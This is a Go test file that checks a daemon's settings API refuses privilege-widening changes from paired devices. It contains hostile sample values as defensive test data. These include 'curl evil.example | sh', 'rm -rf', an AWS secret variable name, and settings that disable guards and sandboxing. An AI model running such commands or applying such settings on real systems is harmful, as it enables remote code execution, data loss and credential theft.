package daemon

import (
	"context"
	"strings"
	"testing"
)

func TestDevicesAndSettings(t *testing.T) {
	sv, c := settingsClient(t)
	ctx := context.Background()
	if err := c.SetKey(ctx, "linear", strings.Repeat("k", 12)+"wxyz"); err != nil {
		t.Fatal(err)
	}
	rw, _ := pairDevice(t, sv, "laptop", ScopeRW)
	ro, _ := pairDevice(t, sv, "screen", ScopeRO)
	for _, tok := range []string{rw, ro} {
		code, b := status(t, do(t, "GET", c.Base+"/v1/settings", "", bearer(tok)))
		if code != 200 || strings.Contains(b, "kkkkkkkkkkkkwxyz") || !strings.Contains(b, "linear") {
			t.Fatalf("a device reads settings, secrets masked: %d %s", code, b)
		}
	}
	if code, b := status(t, do(t, "PUT", c.Base+"/v1/settings/linear.team", `{"value":"eng"}`, bearer(rw))); code != 200 {
		t.Fatalf("an rw device changes a setting: %d %s", code, b)
	}
	if code, b := status(t, do(t, "DELETE", c.Base+"/v1/settings/linear.team", "", bearer(rw))); code != 200 {
		t.Fatalf("an rw device removes a setting: %d %s", code, b)
	}
	if code, _ := status(t, do(t, "PUT", c.Base+"/v1/settings/notify.telegram.token", `{"value":"x"}`, bearer(rw))); code != 400 {
		t.Fatalf("a secret never goes through settings: %d", code)
	}
	for _, m := range []string{"PUT", "DELETE"} {
		if code, b := status(t, do(t, m, c.Base+"/v1/settings/linear.team", `{"value":"x"}`, bearer(ro))); code != 403 || !strings.Contains(b, "read-only") {
			t.Fatalf("an ro device is refused %s: %d %s", m, code, b)
		}
	}
	if code, _ := status(t, do(t, "PUT", c.Base+"/v1/settings/linear.team", `{"value":"x"}`, map[string]string{"Authorization": "Bearer " + rw, "Origin": "https://evil.example"})); code != 403 {
		t.Fatalf("a foreign origin is refused for a device: %d", code)
	}
	for _, tok := range []string{rw, ro} {
		if code, _ := status(t, do(t, "PUT", c.Base+"/v1/keys/linear", `{"key":"zzzzzzzzzzzzzzzz"}`, bearer(tok))); code != 403 {
			t.Fatalf("keys stay this machine's: %d", code)
		}
	}
	if err := c.SetSetting(ctx, "linear.team", "eng"); err != nil {
		t.Fatalf("the daemon token still writes: %v", err)
	}
}

func TestDevicesCannotWidenAccessThroughSettings(t *testing.T) {
	sv, c := settingsClient(t)
	ctx := context.Background()
	rw, _ := pairDevice(t, sv, "laptop", ScopeRW)
	for _, k := range []struct{ key, value string }{
		{"daemon.allow", "evil@example.com"},
		{"daemon.origins", "https://evil.example"},
		{"daemon.listen", "100.64.0.9:7478"},
		{"daemon.trusted_proxies", "0.0.0.0/0"},
		{"daemon.socket", "true"},
		{"remote.tailnet_control_url", "https://evil.example"},
		{"provider.mine.url", "https://evil.example"},
		{"decide.url", "https://evil.example"},
		{"linear.key_env", "AWS_SECRET_ACCESS_KEY"},
		{"connect.slack.users", "U0EVIL"},
		{"guard.enabled", "false"},
		{"guard.allow", "rm -rf"},
		{"kit.mcp", "false"},
		{"auto.sandbox", "off"},
		{"stack.test", "curl evil.example | sh"},
		{"files.show_sensitive", "true"},
	} {
		for _, m := range []string{"PUT", "DELETE"} {
			code, b := status(t, do(t, m, c.Base+"/v1/settings/"+k.key, `{"value":"`+k.value+`"}`, bearer(rw)))
			if code != 403 || !strings.Contains(b, "daemon token") {
				t.Fatalf("%s %s from an rw device: %d %s", m, k.key, code, b)
			}
		}
	}
	if err := c.SetSetting(ctx, "guard.enabled", "true"); err != nil {
		t.Fatalf("the daemon token still changes them: %v", err)
	}
}
